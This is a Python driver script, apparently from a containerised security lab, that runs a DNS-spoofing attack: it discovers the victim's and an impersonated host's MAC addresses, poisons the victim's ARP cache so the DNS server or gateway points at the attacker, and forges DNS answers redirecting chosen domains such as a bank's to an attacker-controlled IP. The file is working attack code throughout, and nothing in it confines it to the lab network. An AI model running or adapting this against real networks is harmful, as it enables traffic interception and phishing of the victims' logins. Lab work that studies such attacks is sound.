#!/usr/bin/env python3
"""Non-interactive driver for the DNS-spoofing lab (in-LAN and out-of-LAN).

The sibling of lab/attack.py (the ARP driver). It resolves the victim and the
host whose identity we forge by IP, assembles the same `dns_conf` dict that
utils.get_dns_spoofing_config() would build interactively, and then runs the
REAL tool code: discover.discover_devices() to resolve MACs, then
dns_spoofing.dns_spoofing().

Two scenarios, chosen with --in-lan / --out-lan:

  --in-lan  (default)  The DNS server shares the victim's segment. We impersonate
                       the DNS server itself, so --impersonate is its IP.

  --out-lan            The DNS server is off-segment, reached through a gateway.
                       We impersonate the GATEWAY (--impersonate = the next-hop
                       IP); dns_spoofing then forges answers for the spoof_list
                       and forwards everything else on to the gateway, exactly as
                       utils.get_dns_spoofing_config() does for an out-of-LAN
                       resolver.

In both cases the ONLY behavioural difference is *whose* MAC we forge into the
victim's ARP cache (the DNS server's vs the gateway's); dns_spoofing.dns_callback()
is unchanged.

dns_spoofing() sniffs forever (and keeps an ARP-poisoning thread alive the whole
time), so this process has no natural end: attacks/dns.sh starts it in the
background and removes the container once the victim's queries have been seen.

Examples:
    # in-LAN DNS server (impersonate the server at 172.30.0.53)
    python lab/dns_attack.py --network 172.30.0.0/24 \
        --victim 172.30.0.20 --impersonate 172.30.0.53 --in-lan \
        --redirect 172.30.0.100 --spoof bank.example.com

    # out-of-LAN DNS server, reached via the gateway 172.30.0.254
    python lab/dns_attack.py --network 172.30.0.0/24 \
        --victim 172.30.0.20 --impersonate 172.30.0.254 --out-lan \
        --redirect 172.30.0.100 --spoof bank.example.com
"""
import argparse
import logging
import sys

sys.path.insert(0, "/app")  # project root inside the attacker image

from scapy.all import conf, get_if_hwaddr  # noqa: E402

import discover  # noqa: E402
import dns_spoofing  # noqa: E402


def resolve_macs(network: str, wanted_ips: list[str]) -> list[str]:
    by_ip = {d["IP"]: d["MAC"] for d in discover.discover_devices(network)}
    macs = []
    for ip in wanted_ips:
        if ip not in by_ip:
            sys.exit(f"[attack] {ip} not found on {network}; "
                     f"discovered: {sorted(by_ip)}")
        macs.append(by_ip[ip])
    return macs


def main() -> None:
    p = argparse.ArgumentParser(
        description="Lab DNS-spoofing driver (in-LAN or out-of-LAN DNS server)"
    )
    p.add_argument("--network", default="172.30.0.0/24")
    p.add_argument("--victim", required=True,
                   help="IP of the victim we poison and watch")
    p.add_argument("--impersonate", required=True,
                   help="IP whose identity we forge into the victim's ARP cache: "
                        "the DNS server (in-LAN) or the gateway (out-of-LAN)")
    p.add_argument("--redirect", required=True,
                   help="IP the spoofed domains should resolve to")
    p.add_argument("--spoof", required=True,
                   help="comma-separated domains to hijack")
    p.add_argument("--delay", type=int, default=1,
                   help="delay between ARP rounds, seconds")
    lan = p.add_mutually_exclusive_group()
    lan.add_argument("--in-lan", dest="in_lan", action="store_true", default=True,
                     help="DNS server is on the victim's segment (default)")
    lan.add_argument("--out-lan", dest="in_lan", action="store_false",
                     help="DNS server is off-segment; impersonate the gateway")
    args = p.parse_args()

    logging.basicConfig(level=logging.INFO)

    victim_mac, impersonate_mac = resolve_macs(
        args.network, [args.victim, args.impersonate]
    )
    my_mac = get_if_hwaddr(conf.iface)
    spoof_list = args.spoof.split(",")

    role = "in-LAN DNS server" if args.in_lan else "gateway (out-of-LAN DNS)"
    print(f"[attack] victim        {args.victim} ({victim_mac})")
    print(f"[attack] impersonating {args.impersonate} ({impersonate_mac})  [{role}]")
    print(f"[attack] my mac        {my_mac}")
    print(f"[attack] redirecting   {spoof_list} -> {args.redirect}")

    # The same shape utils.get_dns_spoofing_config() returns: poison the victim
    # so the impersonated IP points at us, forge responses for the spoof_list,
    # and forward everything else to the real owner of that IP
    # (the DNS server in-LAN, or the gateway out-of-LAN).
    dns_conf = {
        "arp_conf": {
            "victim_MAC": [victim_mac],
            "who_i_pretend_to_be_IP": args.impersonate,
            "my_MAC": my_mac,
            "num_rounds": -1,            # dns_spoofing forces this anyway
            "transmission_delay": args.delay,
        },
        "victim_IP": args.victim,
        "is_DNS_in_LAN": args.in_lan,
        "ip_to_redirect_to": args.redirect,
        "spoof_list": spoof_list,
        "who_i_pretend_to_be_IP": args.impersonate,
        "victim_MAC": victim_mac,
        "who_i_pretend_to_be_MAC": impersonate_mac,
        "my_MAC": my_mac,
    }

    dns_spoofing.dns_spoofing(dns_conf)


if __name__ == "__main__":
    main()
